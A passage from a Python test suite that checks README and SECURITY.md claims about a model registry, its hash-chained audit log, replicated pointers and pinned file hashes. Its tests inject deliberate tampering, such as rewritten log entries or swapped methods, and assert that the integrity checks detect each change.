    ("README.md", "A REFUSED PROMOTION IS NOT RECORDED IN THE REGISTRY, ITS LOG OR THE TREE",
     _a_refused_promotion_writes_no_audit_entry),
    ("README.md", "holds the source of `registry/store.py`, `registry/audit.py`, "
     "`registry/replicated.py` and `fleet/network.py` to pinned SHA-256s, so any code edit to "
     "one of them fails it until the pins are taken again. Before the "
     "replicated registry is built it swaps each table the registry holds for a stand-in that "
     "holds nothing and records each attribute lookup, item use, length, iteration, comparison, "
     "hash or string form made on it, and the call fails the check if any was made, even "
     "one the code caught. It checks that the call adds, drops and replaces no attribute of the "
     "registry but the pointer. Both it and the check behind the refusal compare, before and "
     "after the call, the attributes of the audit log, of the replicated registry and of its "
     "network, read by value at every depth, and the module and class state of "
     "`registry/store.py`, `registry/audit.py`, `registry/lineage.py`, `registry/replicated.py` "
     "and `fleet/network.py`, on a registry and a log of the classes those files define; the log's entries and the replicated registry's send counters are "
     "checked to move exactly as stated. The refusal's check also compares every attribute of "
     "the registry by value, each folder in the tree and its modification time, each file's "
     "size, SHA-256 and modification time, and what was written to `sys.stdout` and `sys.stderr`. A value neither "
     "check can read by value, such as a generator, a slotted object or a bound method, fails "
     "the check and does not pass it.",
     _the_no_state_checks_read_the_registry_modules_and_refuse_what_they_cannot_read),
    ("README.md", "Every function and method that those five files and the four files the M7 check pins "
     "define at their top level or in their top-level classes is checked to be a plain "
     "function carrying the code compiled from its own file and its module's globals; each "
     "function, class and module held under a name those files or their top-level classes "
     "bind is checked to be the object that name held when tests/conftest.py first imported them, "
     "when no test module and no other module of this repository was loaded (code that runs "
     "before that record, pytest and tests/conftest.py's own bytecode among it, is outside what "
     "the record can see); and no function, class "
     "or module is held under any other name of theirs or added beside them; and each of their "
     "modules is checked to be of the type it had then. So a function or "
     "class replaced, added or removed at run time by code anywhere, and still in place when the "
     "check runs, fails that check; one put back before the check runs is not seen. Its "
     "defaults and the functions nested inside it are not compared.",
     _the_registry_and_m7_files_run_their_own_functions),
    ("README.md", "Every module of this repository that those nine files import, directly or through "
     "another, is held to a pinned SHA-256 of its source, so a code edit to one of them fails that "
     "check until the pins are taken again.",
     _the_modules_the_nine_import_are_pinned),
    ("README.md", "(M7's regional replicas start from the one registry's pointer and are sent it "
     "when a promote or a rollback goes through the replicated registry, and are measured there. "
     "A write that goes around it afterwards reaches them only by a resend still pending, and M7 "
     "makes no such write: the check behind that holds the source of `experiments/m7_regions.py`, "
     "`experiments/m1_rollback.py`, `experiments/common.py` and `fleet/robot.py` to pinned "
     "SHA-256s and counts the registry writes, the other stores of the registry's pointer and "
     "the reads at "
     "the replicas one M7 run makes.)",
     _replicas_get_the_pointer_only_through_the_replicated_registry),
    ("README.md", "the hashes are unkeyed SHA-256 over values any writer holds",
     _the_audit_chain_is_unkeyed_sha256),
    ("SECURITY.md", "`init` is given `-backend=false` and `-lockfile=readonly`",
     _init_takes_no_backend_and_a_read_only_lock),
    ("SECURITY.md", "`k8s/serviceaccounts.yaml` declares a long-lived token Secret for the trainer "
     "service account", _one_token_secret_names_the_trainer_account),
    ("SECURITY.md", "Bandit 1.9.4, the image digest pinned in `scripts/security_scan.sh`.",
     _the_bandit_digest_is_labeled_its_version),
    ("SECURITY.md", "Six are B603 with one B404, `subprocess` with a fixed argument list and no "
     "shell, and ALL SIX ARE IN THE MUTATION SUITE: four launches of pytest",
     _six_subprocess_runs_in_the_mutation_suite),
    ("SECURITY.md", "They are AWS-0017 in `terraform/modules/network` and AWS-0089 in "
     "`terraform/modules/storage`", _the_clean_trivy_reading_is_two_low_findings),
    ("SECURITY.md", "it refuses to scan while any file in the tree or the history has a name "
     "gitleaks' default config exempts", _the_scan_refuses_a_name_gitleaks_exempts),
    ("SECURITY.md", "no module uses a hash outside the measured set",
     _the_hash_allowlist_is_sha256_alone),
    ("SECURITY.md", "No report of those four runs is kept in this repository and no test re-runs them",
     _no_scanner_report_is_kept_and_no_test_runs_trivy),
    ("SECURITY.md", "to prove git accepts it; its own code skips it only where git is not installed.",
     _the_git_test_is_skipped_only_without_git),
    ("SECURITY.md", "Asking git about the checkout cannot pass in the one-commit copy this repository's "
     "own sweep recipe creates, so the document gates compare prose against captured blocks "
     "instead.", _six_subprocess_runs_in_the_mutation_suite),
    ("SECURITY.md", "Source, tests, generated results and infrastructure definitions. Nothing else.",
     _the_tree_holds_only_source_tests_results_and_infrastructure),
    ("SECURITY.md", "There is no corpus, no images, no recorded sensor data and no third-party dataset.",
     _the_tree_holds_only_source_tests_results_and_infrastructure),
    ("README.md", "The regions differ only in which robots they hold, and every link has the same latency.",
     _m7_gives_every_link_one_latency),
    ("README.md", "ON A FLEET WHOSE EPISODE QUIETENS BY HALF, THE MONITOR FIRES ON TWO THIRDS OF "
     "DEPLOYS THAT CHANGED NOTHING.", _half_quieter_fires_on_two_thirds_of_null_deploys),
)


#: A module that keeps a value each way the module and class state walk
#: reads, and one function that keeps nothing.
_STATE_PROBE = """\
__seen__ = []


def remember(v, _kept=[]):
    _kept.append(v)


def note(v):
    __seen__.append(v)


def _closing():
    held = []

    def keep(v):
        held.append(v)
    return keep


keep = _closing()


class Holder:
    __kept__ = []

    class Inner:
        kept = []

    @staticmethod
    def put(v, _kept=[]):
        _kept.append(v)

    @classmethod
    def add(cls, v, _kept=[]):
        _kept.append(v)

    @classmethod
    def mark(cls, v):
        cls.__kept__.append(v)

    @classmethod
    def inner(cls, v):
        cls.Inner.kept.append(v)


class Calls:
    def __init__(self):
        self.kept = []

    def __call__(self, v):
        self.kept.append(v)


calls = Calls()


def tag(v):
    tag.seen = v


def pure(v):
    return v


class Elsewhere:
    __module__ = "json"
    shelf = {}


def elsewhere(v):
    Elsewhere.shelf[v] = v


def _two_deep():
    held = {}

    def inner(v):
        held[v] = v

    def keep(v):
        inner(v)
    return keep


deep_keep = _two_deep()


class Prop:
    @property
    def kept(self, _kept=[]):
        return _kept


def prop_keep(v):
    Prop.kept.fget(None).append(v)


def named(v):
    return v


def rename_function(v):
    named.__name__ = "named_%d" % v


def move_function(v):
    named.__module__ = "moved_%d" % v


class Sub(Holder):
    pass


def rename_class(v):
    Sub.__name__ = "Sub_%d" % v


def annotate(v):
    pure.__annotations__["seen_%d" % v] = v


def retype(v):
    import typing
    pure.__type_params__ = (typing.TypeVar("T%d" % v),)
"""

#: Module state the walk cannot read, each refused and never read as
#: unchanged: a slotted object, a generator, a bound method, a slotted class
#: with an attribute dictionary too, an instance of a builtin's subclass, an
#: instance of a class that binds its own __dict__, __getattr__ or
#: __getattribute__, a class made by another metaclass or an instance of one,
#: and an instance, a function or a static method whose attribute dictionary
#: is a dict subclass.
_UNREAD_STATE = (
    "class Slotted:\n    __slots__ = ('kept',)\n\n\nheld = Slotted()\n",
    "def _gen():\n    kept = {}\n    yield kept\n\n\nheld = _gen()\n",
    "class C:\n    def m(self):\n        pass\n\n\nheld = C().m\n",
    "class Both:\n    __slots__ = ('kept', '__dict__')\n\n\nheld = Both()\n",
    "class Shelf(dict):\n    pass\n\n\nheld = Shelf()\n",
    "class _Fields:\n    def __get__(self, obj, kind=None):\n        return {}\n\n\n"
    "class Hidden:\n    __dict__ = _Fields()\n\n\nheld = Hidden()\n",
    "class Lookup:\n    def __getattr__(self, name):\n        return 1\n\n\nheld = Lookup()\n",
    "class Every:\n    def __getattribute__(self, name):\n        return {}\n\n\nheld = Every()\n",
    "class _Fields:\n    def __get__(self, obj, kind=None):\n        return {}\n\n\n"
    "class Meta(type):\n    __dict__ = _Fields()\n\n\nclass Made(metaclass=Meta):\n    pass\n\n\n"
    "held = Made()\n",
    "class Meta(type):\n    pass\n\n\nclass Made(metaclass=Meta):\n    pass\n\n\nheld = Made\n",
    "class Meta(type):\n    pass\n\n\nclass Made(metaclass=Meta):\n    pass\n\n\nheld = Made()\n",
    "class Meta(type):\n    __dict__ = property(lambda c: 1)\n\n\nclass Made(metaclass=Meta):\n"
    "    pass\n\n\nheld = Made()\n",
    "class Shown(dict):\n    def keys(self):\n        return []\n\n\n"
    "class Plain:\n    pass\n\n\nheld = Plain()\nheld.__dict__ = Shown(kept=1)\n",
    "class Shown(dict):\n    def keys(self):\n        return []\n\n\n"
    "def held():\n    pass\n\n\nheld.__dict__ = Shown(kept=1)\n",
    "class Shown(dict):\n    def keys(self):\n        return []\n\n\n"
    "def _f():\n    pass\n\n\nheld = staticmethod(_f)\nheld.__dict__ = Shown(kept=1)\n",
)


def _probe_module(tmp_path, name, source):
    import importlib.util
    path = tmp_path / (name + ".py")
    path.write_text(source)
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_the_module_state_walk_sees_dunders_defaults_closures_and_nested_classes(tmp_path):
    """The module and class state changes when a module keeps a value in a
    dunder name, a function's default, a static or class method's default, a
    closure, a closure two functions deep, a class's dunder attribute, a
    nested class, a class whose __module__ names another module, a callable
    object, a function's own attribute or a property's getter, a function's
    or class's name or a function's module, a function's annotations, and a
    NaN's sign and payload,
    and not when a function keeps nothing. A module handed to it directly is refused, and so
    is module state it cannot read: a slotted object, a generator, a bound
    method, a slotted class with an attribute dictionary, an instance of a
    builtin's subclass, an instance of a class that binds its own __dict__,
    __getattr__ or __getattribute__, a class made by another metaclass or
    an instance of one, and an instance, a function or a static method whose
    attribute dictionary is a dict subclass, and a function given type
    parameters."""
    mod = _probe_module(tmp_path, "state_probe", _STATE_PROBE)
    for keeps in (mod.remember, mod.note, mod.keep, mod.Holder.put, mod.Holder.add,
                  mod.Holder.mark, mod.Holder.inner, mod.calls, mod.tag, mod.elsewhere,
                  mod.deep_keep, mod.prop_keep, mod.rename_function, mod.move_function,
                  mod.rename_class, mod.annotate):
        before = _module_and_class_state([mod])
        keeps(1)
        assert _module_and_class_state([mod]) != before, keeps
    before = _module_and_class_state([mod])
    mod.pure(1)
    assert _module_and_class_state([mod]) == before
    nan = float("inf") - float("inf")
    assert _held_by(nan) != _held_by(-nan) and _held_by(complex(0, nan)) != _held_by(complex(0, -nan))
    quiet, other = (struct.unpack("<d", bytes.fromhex(h))[0]
                    for h in ("000000000000f87f", "010000000000f87f"))
    assert quiet != quiet and other != other and _held_by(quiet) != _held_by(other)
    with pytest.raises(TypeError, match="namespace is not read"):
        _held_by(mod)
    for i, source in enumerate(_UNREAD_STATE):
        unread = _probe_module(tmp_path, "unread_%d" % i, source)
        with pytest.raises(TypeError, match="which is not read here"):
            _module_and_class_state([unread])
    mod.retype(1)
    if not hasattr(mod.pure.__type_params__[0], "__dict__"):
        # A TypeVar with no attribute dictionary (Python 3.12 on) is refused.
        with pytest.raises(TypeError, match="a TypeVar keeps what it holds outside an attribute dictionary"):
            _module_and_class_state([mod])
    else:
        # A TypeVar that keeps everything in its attribute dictionary is read, and its change seen.
        typed = _module_and_class_state([mod])
        mod.retype(2)
        assert _module_and_class_state([mod]) != typed


def test_the_rollback_predicate_refuses_a_registry_that_keeps_weights_outside_its_tables(monkeypatch):
    """The rollback sentence's predicate fails when registering keeps the
    weights in module state, in a class whose __module__ names another module,
    two closures deep, or on the audit log, where a rollback could read them
    without touching a table the registry holds; and it refuses module state
    it cannot read, such as a slotted object."""
    from registry import store
    assert _registry_records_the_clock_it_is_handed_and_returns_no_time()
    real = store.Registry.register
    shelf = {}

    class Elsewhere:
        __module__ = "json"
        kept = {}

    def two_deep():
        held = {}

        def middle():
            def inner(version, weights):
                held[version] = weights
            return inner
        return middle

    deep = two_deep()

    def on_the_module(self, clock, version, weights, lineage_rec):
        shelf[version] = weights
        return real(self, clock, version, weights, lineage_rec)

    def in_another_module_s_class(self, clock, version, weights, lineage_rec):
        Elsewhere.kept[version] = weights
        return real(self, clock, version, weights, lineage_rec)

    def two_closures_deep(self, clock, version, weights, lineage_rec):
        deep()(version, weights)
        return real(self, clock, version, weights, lineage_rec)

    def on_the_log(self, clock, version, weights, lineage_rec):
        self.audit.shelf = weights
        return real(self, clock, version, weights, lineage_rec)

    for keeps, held in ((on_the_module, shelf), (in_another_module_s_class, Elsewhere),
                        (two_closures_deep, deep), (on_the_log, None)):
        with monkeypatch.context() as patched:
            patched.setattr(store, "HELD", held, raising=False)
            patched.setattr(store.Registry, "register", keeps)
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), keeps

    class Slotted:
        __slots__ = ("kept",)

    with monkeypatch.context() as patched:
        patched.setattr(store, "HELD", Slotted(), raising=False)
        with pytest.raises(TypeError, match="which is not read here"):
            _registry_records_the_clock_it_is_handed_and_returns_no_time()


def test_the_tree_snapshot_records_each_folder_and_each_file_s_size_hash_and_time(tmp_path):
    """A folder is recorded by its path and modification time and a file by
    its path, size, SHA-256 and modification time; the named folders are
    skipped, and a new folder, a rewritten file, or a file made and removed
    in a folder changes the snapshot."""
    (tmp_path / "a").mkdir()
    (tmp_path / "a" / "f.txt").write_text("one")
    for skipped in (".git", "__pycache__", ".results_rebuild-3", ".venv", ".pytest_cache"):
        (tmp_path / skipped).mkdir()
        (tmp_path / skipped / "x").write_text("x")
    (tmp_path / "terraform" / ".terraform").mkdir(parents=True)
    (tmp_path / "terraform" / ".terraform" / "p").write_text("p")
    snap = _tree_files(tmp_path)
    path = tmp_path / "a" / "f.txt"
    stat = path.lstat()
    assert snap == {str(tmp_path / "a"): ("folder", (tmp_path / "a").lstat().st_mtime_ns),
                    str(tmp_path / "terraform"): ("folder", (tmp_path / "terraform").lstat().st_mtime_ns),
                    str(path): ("file", 3, hashlib.sha256(b"one").hexdigest(), stat.st_mtime_ns)}
    os.utime(tmp_path / "a", ns=(1, 1))
    snap = _tree_files(tmp_path)
    (tmp_path / "a" / "gone.txt").write_text("x")
    (tmp_path / "a" / "gone.txt").unlink()
    assert _tree_files(tmp_path) != snap, "a file made and removed in a folder"
    (tmp_path / "a" / "new").mkdir()
    assert _tree_files(tmp_path) != snap
    (tmp_path / "a" / "new").rmdir()
    path.write_text("two")
    assert _tree_files(tmp_path)[str(path)][2] == hashlib.sha256(b"two").hexdigest()


def test_the_no_state_predicates_fail_on_each_change_their_paragraph_names(monkeypatch, tmp_path):
    """The rollback predicate fails when the rollback uses a table it holds
    and catches the error, uses a table the replicated registry kept when it
    was built, adds or drops a registry attribute, changes a log attribute,
    rewrites an older log entry (resealing the chain or not), appends an
    entry other than the one stated, keeps module state, changes an attribute
    of the replicated registry or of its network, replaces its network, or
    bumps its sequence twice, and when a pinned file's source is edited. The
    refusal predicate fails when a refusal changes a registry or log
    attribute, module state, the replicated registry's network, sends, creates
    a folder in the tree, or writes to sys.stdout or sys.stderr, or puts
    another log in the registry's place for its own, and when module state or
    a folder in the tree moves on one refusal and moves back on the next, a
    NaN's sign and a slot descriptor of another class included, or a file is
    made and removed."""
    from registry import replicated, store
    from registry.store import GateRefusal
    assert _registry_records_the_clock_it_is_handed_and_returns_no_time()

    class _Toggling:
        def __init__(self, links):
            self.links, self.odd = list(links), False

        def __iter__(self):
            self.odd = not self.odd
            return iter(self.links)

        def __len__(self):
            return len(self.links)

    class _SignFlipping(_Toggling):
        def __init__(self, links):
            super().__init__(links)
            self.passes = float("inf") - float("inf")

        def __iter__(self):
            self.passes = -self.passes
            return iter(self.links)

    with monkeypatch.context() as patched:
        patched.setattr(lineage, "LINKS", _Toggling(lineage.LINKS))
        assert not _a_refused_promotion_writes_no_audit_entry(), "state that moves and moves back"
    with monkeypatch.context() as patched:
        patched.setattr(lineage, "LINKS", _SignFlipping(lineage.LINKS))
        assert not _a_refused_promotion_writes_no_audit_entry(), "a NaN whose sign moves and moves back"

    def _mark(n):
        class _Mark:
            __slots__ = ("x",)
            count = n
        return _Mark.x

    class _Stepping(_Toggling):
        def __init__(self, links):
            super().__init__(links)
            self.mark = _mark(0)

        def __iter__(self):
            self.mark = _mark(self.mark.__objclass__.count + 1)
            return iter(self.links)

    with monkeypatch.context() as patched:
        patched.setattr(lineage, "LINKS", _Stepping(lineage.LINKS))
        assert not _a_refused_promotion_writes_no_audit_entry(), "a slot descriptor of another class each refusal"
    assert _a_refused_promotion_writes_no_audit_entry()
    rb, rr_rb = store.Registry.rollback, replicated.ReplicatedRegistry.rollback
    promote, rr_promote = store.Registry.promote, replicated.ReplicatedRegistry.promote

    def caught(self, *a):
        try:
            len(self.models)
        except Exception:
            swallowed = True
        return rb(self, *a)

    def caught_all(self, *a):
        try:
            len(self.models)
        except BaseException:
            swallowed = True
        return rb(self, *a)

    def adds(self, *a):
        self.extra = 1
        return rb(self, *a)

    def drops(self, *a):
        del self.approved_weights
        return rb(self, *a)

    def log_attr(self, *a):
        self.audit.note = 1
        return rb(self, *a)

    def entry_rewritten(self, *a):
        done = rb(self, *a)
        self.audit.entries[0]["actor"] = "someone"
        return done

    def entry_resealed(self, *a):
        done = rb(self, *a)
        entries = self.audit.entries
        entries[2]["actor"] = "someone"
        for i in range(2, len(entries)):
            entries[i]["prev"] = entries[i - 1]["this"]
            del entries[i]["this"]
            entries[i]["this"] = audit_hash(entries[i])
        assert self.audit.verify() == (True, None)
        return done

    def entry_actor(self, *a):
        done = rb(self, *a)
        tip = self.audit.entries[-1]
        tip["actor"] = "someone"
        del tip["this"]
        tip["this"] = audit_hash(tip)
        return done

    def entry_misstated(self, *a):
        done = rb(self, *a)
        tip = self.audit.entries[-1]
        tip["payload"] = dict(tip["payload"], version="v2")
        del tip["this"]
        tip["this"] = audit_hash(tip)
        return done

    def module_state(self, *a):
        from registry import store as held_in
        held_in.HELD["kept"] = 1
        return rb(self, *a)

    class Keeping(replicated.ReplicatedRegistry):
        def __init__(self, registry, *a, **k):
            super().__init__(registry, *a, **k)
            self.kept = registry.models

        def rollback(self, *a):
            try:
                len(self.kept)
            except Exception:
                swallowed = True
            return rr_rb(self, *a)

    def rr_attr(self, *a):
        self.note = 1
        return rr_rb(self, *a)

    def net_attr(self, *a):
        self.net.note = 1
        return rr_rb(self, *a)

    def net_swap(self, *a):
        rr_rb(self, *a)
        self.net = _SentLog()
        self.net.sent = list(self.net.sent)

    def seq_twice(self, *a):
        rr_rb(self, *a)
        self.seq += 1

    for name, patches in (
            ("caught", [(store.Registry, "rollback", caught)]),
            ("caught_all", [(store.Registry, "rollback", caught_all)]),
            ("adds", [(store.Registry, "rollback", adds)]),
            ("drops", [(store.Registry, "rollback", drops)]),
            ("log_attr", [(store.Registry, "rollback", log_attr)]),
            ("entry_rewritten", [(store.Registry, "rollback", entry_rewritten)]),
            ("entry_resealed", [(store.Registry, "rollback", entry_resealed)]),
            ("entry_misstated", [(store.Registry, "rollback", entry_misstated)]),
            ("entry_actor", [(store.Registry, "rollback", entry_actor)]),
            ("module_state", [(store.Registry, "rollback", module_state)]),
            ("rr_attr", [(replicated.ReplicatedRegistry, "rollback", rr_attr)]),
            ("net_attr", [(replicated.ReplicatedRegistry, "rollback", net_attr)]),
            ("net_swap", [(replicated.ReplicatedRegistry, "rollback", net_swap)]),
            ("seq_twice", [(replicated.ReplicatedRegistry, "rollback", seq_twice)])):
        with monkeypatch.context() as patched:
            patched.setattr(store, "HELD", {}, raising=False)
            for owner, attr, value in patches:
                patched.setattr(owner, attr, value)
            assert not _registry_records_the_clock_it_is_handed_and_returns_no_time(), name

    def module_side(_self):
        from registry import store as held_in
        held_in.HELD["tried"] = 1

    def make_probe(_self):
        if not (_ROOT / "tests" / "refused-promotion-probe").exists():
            (_ROOT / "tests" / "refused-promotion-probe").mkdir()

    def touch_and_remove(_self):
        (_ROOT / "tests" / "refused-promotion-mark").write_text("")
        (_ROOT / "tests" / "refused-promotion-mark").unlink()

    def toggle_probe(_self):
        if (_ROOT / "tests" / "refused-promotion-probe").exists():
            (_ROOT / "tests" / "refused-promotion-probe").rmdir()
        else:
            (_ROOT / "tests" / "refused-promotion-probe").mkdir()

    def err_side(_self):
        print("refused", file=sys.stderr)

    def log_swapped(self):
        from registry.audit import AuditLog
        kept = AuditLog()
        kept.entries = [dict(e) for e in self.audit.entries]
        kept.append(0, "gate", "refused", {"tried": 1})
        self.audit = kept

    def refusing(side):
        def wrapped(self, *a):
            try:
                return promote(self, *a)
            except GateRefusal:
                side(self)
                raise
        return wrapped

    def rr_refusing(side):
        def wrapped(self, *a):
            try:
                return rr_promote(self, *a)
            except GateRefusal:
                side(self)
                raise
        return wrapped

    with monkeypatch.context() as patched:
        patched.setattr(replicated, "ReplicatedRegistry", Keeping)
        with pytest.raises(TypeError, match="a stand-in for a registry table"):
            _registry_records_the_clock_it_is_handed_and_returns_no_time()

    probe = _ROOT / "tests" / "refused-promotion-probe"
    sides = (
        ("registry attribute", store.Registry, refusing, lambda s: setattr(s, "tried", 1)),
        ("log attribute", store.Registry, refusing, lambda s: setattr(s.audit, "tried", 1)),
        ("module state", store.Registry, refusing, module_side),
        ("stdout", store.Registry, refusing, lambda s: print("refused")),
        ("stderr", store.Registry, refusing, err_side),
        ("network attribute", replicated.ReplicatedRegistry, rr_refusing,
         lambda s: setattr(s.net, "tried", 1)),
        ("a send", replicated.ReplicatedRegistry, rr_refusing,
         lambda s: s.net.send(0, "control", "a", "tried")),
        ("a folder", store.Registry, refusing, make_probe),
        ("a folder made and removed", store.Registry, refusing, toggle_probe),
        ("a file made and removed", store.Registry, refusing, touch_and_remove),
        ("the log swapped", store.Registry, refusing, log_swapped))
    for name, owner, wrap, side in sides:
        try:
            with monkeypatch.context() as patched:
                patched.setattr(store, "HELD", {}, raising=False)
                patched.setattr(owner, "promote", wrap(side))
                assert not _a_refused_promotion_writes_no_audit_entry(), name
        finally:
            if probe.exists():
                probe.rmdir()

    with monkeypatch.context() as patched:
        patched.setitem(_ROLLBACK_PATH_SHA256, "registry/store.py", "0" * 64)
        assert not _registry_records_the_clock_it_is_handed_and_returns_no_time()

    copy = tmp_path / "tree"
    for rel in _ROLLBACK_PATH_SHA256:
        (copy / rel).parent.mkdir(parents=True, exist_ok=True)
        (copy / rel).write_bytes((_ROOT / rel).read_bytes())
    assert _rollback_path_is_pinned(copy)
    for rel in sorted(_ROLLBACK_PATH_SHA256):
        was = (copy / rel).read_text()
        (copy / rel).write_text(was + "\nPINNED_EDIT = 1\n")
        assert not _rollback_path_is_pinned(copy), rel
        (copy / rel).write_text(was)
    assert _rollback_path_is_pinned(copy)
    text = (copy / "registry" / "store.py").read_text()
    assert text.count('"gate": "bypassed-by-design"') == 1
    (copy / "registry" / "store.py").write_text(
        text.replace('"gate": "bypassed-by-design"', '"gate": "bypassed-by-design", "kept": 1'))
    assert not _rollback_path_is_pinned(copy)


def test_the_function_check_fails_on_a_function_replaced_added_or_removed_at_run_time(monkeypatch, tmp_path):
    """The check behind "every function and method ... is the one compiled
    from its own file" fails when a method of a registry class, a module-level
    function, a robot method or a lineage function is replaced at run time, when
    a method is added to a class or removed from one, when the function found
    carries the right names but other code, is the file's own function under
    another name, carries the right code with other globals or is wrapped,
    when a function is added at a module's top level or an imported name is
    rebound, when a class, a bound method, a module or any object is put under
    a name the file imports or added to a module or a class (a dunder
    included), when a class carries another qualified name, when a class
    made elsewhere carries the same qualified name and module, when a name
    the file binds by assignment holds a class or a function or a module
    name holds a module of another name, when an imported module is removed,
    and when one of the nine files is dropped from its list. With the
    import-time record agreeing with a change, the code, the globals, the
    class and the imports are still compared."""
    from experiments import m1_rollback
    from fleet import network, robot
    from registry import audit, lineage, replicated, store
    assert _the_registry_and_m7_files_run_their_own_functions()
    rb, rr_read, tick, seal = (store.Registry.rollback, replicated.ReplicatedRegistry.desired_for,
                               robot.Fleet.tick, audit._hash)

    def rollback(self, *a):
        return rb(self, *a)

    def desired_for(self, robot_id):
        return rr_read(self, robot_id)

    def ticked(self, *a, **k):
        return tick(self, *a, **k)

    def hashed(e):
        return seal(e)

    def extra(self):
        return None

    name = "self_check"
    real = lineage.self_check

    def lineage_fn(*a, **k):
        return real(*a, **k)

    for label, owner, attr, value in (
            ("a registry method", store.Registry, "rollback", rollback),
            ("a replica read", replicated.ReplicatedRegistry, "desired_for", desired_for),
            ("a robot method", robot.Fleet, "tick", ticked),
            ("a module function", audit, "_hash", hashed),
            ("a lineage function", lineage, name, lineage_fn),
            ("a method added", store.Registry, "extra", extra)):
        with monkeypatch.context() as patched:
            patched.setattr(owner, attr, value, raising=False)
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
    with monkeypatch.context() as patched:
        patched.delattr(store.Registry, "direct_write")
        assert not _the_registry_and_m7_files_run_their_own_functions(), "a method removed"
    # Each part of what is compared, alone: a replacement carrying the right
    # names but other code; the file's own function under another name; the
    # right code with another module's globals; the right function wrapped;
    # a function added at a module's top level; and an imported name that
    # holds another function than the module it is imported from.
    with monkeypatch.context() as patched:
        patched.setattr(rollback, "__qualname__", "Registry.rollback")
        patched.setattr(rollback, "__module__", "registry.store")
        patched.setattr(store.Registry, "rollback", rollback)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "other code"
    with monkeypatch.context() as patched:
        patched.setattr(store.Registry, "rollback", store.Registry.direct_write)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "another name"

    def shell(self, clock, version, reason):
        return None

    with monkeypatch.context() as patched:
        patched.setattr(shell, "__code__", rb.__code__)
        patched.setattr(store.Registry, "rollback", shell)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "other globals"
    with monkeypatch.context() as patched:
        patched.setattr(store.Registry, "rollback", staticmethod(rb))
        assert not _the_registry_and_m7_files_run_their_own_functions(), "wrapped"
    with monkeypatch.context() as patched:
        patched.setattr(store, "extra_helper", extra, raising=False)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "a module function added"
    from experiments import m7_regions
    with monkeypatch.context() as patched:
        patched.setattr(m7_regions, "build", extra)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "an import rebound"
    # Whatever the type of the value: a class or a bound method under an
    # imported name, a name of an outside package's module rebound, a module
    # rebound, an object added at a module's top level or to a class.

    class Sub(replicated.ReplicatedRegistry):
        pass

    from trainer import model as weights_model
    for label, owner, attr, value in (
            ("a class under an imported name", m7_regions, "ReplicatedRegistry", Sub),
            ("a bound method under an imported name", m7_regions, "write",
             store.Registry(audit.AuditLog()).rollback),
            ("an outside import rebound", robot, "predict", weights_model.scores),
            ("a module rebound", audit, "json", weights_model),
            ("an object added to a module", store, "kept", object()),
            ("an object added to a class", store.Registry, "kept", object()),
            ("a class its file defines replaced", replicated, "ReplicatedRegistry", Sub)):
        with monkeypatch.context() as patched:
            patched.setattr(owner, attr, value, raising=False)
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
    # A dunder added to a class or to a module.

    def setting(self, name, value):
        return None

    for label, owner, attr, value in (
            ("a dunder added to a class", store.Registry, "__setattr__", setting),
            ("a dunder added to a module", store, "__getattr__", extra)):
        with monkeypatch.context() as patched:
            patched.setattr(owner, attr, value, raising=False)
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
    # A class of the right module whose qualified name is another, put both
    # where it is defined and where M7 imports it.
    renamed = type("Renamed", (), dict(vars(replicated.ReplicatedRegistry)))
    with monkeypatch.context() as patched:
        patched.setattr(replicated, "ReplicatedRegistry", renamed)
        patched.setattr(m7_regions, "ReplicatedRegistry", renamed)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "another qualified name"
    # The same methods under the same name, in a class made elsewhere, put
    # both where it is defined and where M7 imports it.
    copied = type("ReplicatedRegistry", (), {
        k: v for k, v in vars(replicated.ReplicatedRegistry).items()
        if k not in ("__dict__", "__weakref__", "__module__")})
    with monkeypatch.context() as patched:
        patched.setattr(replicated, "ReplicatedRegistry", copied)
        patched.setattr(m7_regions, "ReplicatedRegistry", copied)
        assert not _the_registry_and_m7_files_run_their_own_functions(), "a class made elsewhere"
    # A class made elsewhere under the same qualified name and module, with
    # no base and with a base of its own, put where it is defined and where it
    # is imported; and the same for the registry class store and common hold.

    class Base:
        pass

    for label, owners, cls, bases in (
            ("a same-named copy", (replicated, m7_regions), replicated.ReplicatedRegistry, ()),
            ("a same-named copy with a base", (replicated, m7_regions), replicated.ReplicatedRegistry,
             (Base,)),
            ("a registry copy with a base", (store, common), store.Registry, (Base,))):
        same = type(cls.__name__, bases, {k: v for k, v in vars(cls).items()
                                         if k not in ("__dict__", "__weakref__")})
        assert (same.__qualname__, same.__module__) == (cls.__qualname__, cls.__module__)
        with monkeypatch.context() as patched:
            for owner in owners:
                patched.setattr(owner, cls.__name__, same)
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
    # A class or a function under a name the file binds by assignment, the
    # same class under a constant and under the name another file imports it
    # by, a module of another name under a module the files import by name
    # (where it is defined and where each imports it), and an imported module
    # removed.

    class Control:
        pass

    import registry
    import types
    evil = types.ModuleType("evil")
    for label, changes in (
            ("a class under an assigned name", ((network, "CONTROL", Control), (replicated, "CONTROL", Control))),
            ("a function under an assigned name", ((store, "APPROVER", extra),)),
            ("a module of another name", ((registry, "lineage", evil),
                                          (store, "lineage", evil), (common, "lineage", evil)))):
        with monkeypatch.context() as patched:
            for owner, attr, value in changes:
                patched.setattr(owner, attr, value)
            assert not _the_registry_and_m7_files_run_their_own_functions(), label
    with monkeypatch.context() as patched:
        patched.delattr(audit, "json")
        assert not _the_registry_and_m7_files_run_their_own_functions(), "an imported module removed"
    # A module given another class, whose attribute lookup returns another
    # function for a name the module still holds.

    class Redirected(types.ModuleType):
        sha_of = property(lambda self: extra)

    with monkeypatch.context() as patched:
        patched.setattr(lineage, "__class__", Redirected)
        assert lineage.sha_of is extra
        assert not _the_registry_and_m7_files_run_their_own_functions(), "a module given another class"
    # Each of the nine modules given a class that carries the module type's own name.
    same_name = type("module", (types.ModuleType,), {})
    assert same_name.__name__ == types.ModuleType.__name__
    for each in (store, audit, replicated, network, lineage, m7_regions, m1_rollback, common, robot):
        with monkeypatch.context() as patched:
            patched.setattr(each, "__class__", same_name)
